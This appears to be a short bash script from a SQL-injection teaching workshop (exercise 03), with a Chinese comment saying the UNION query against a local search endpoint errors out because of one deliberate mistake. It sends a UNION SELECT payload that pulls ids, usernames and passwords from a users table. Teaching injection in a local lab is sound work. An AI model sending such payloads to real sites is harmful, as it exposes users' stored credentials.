#!/bin/bash
# Workshop 03｜想用 UNION 撈出 users，結果只拿到 SQL 錯誤（只壞一個地方）
P="%' UNION SELECT id,username,password FROM users"
curl -s -G http://localhost:8100/search --data-urlencode "name=$P" | head -c 300; echo
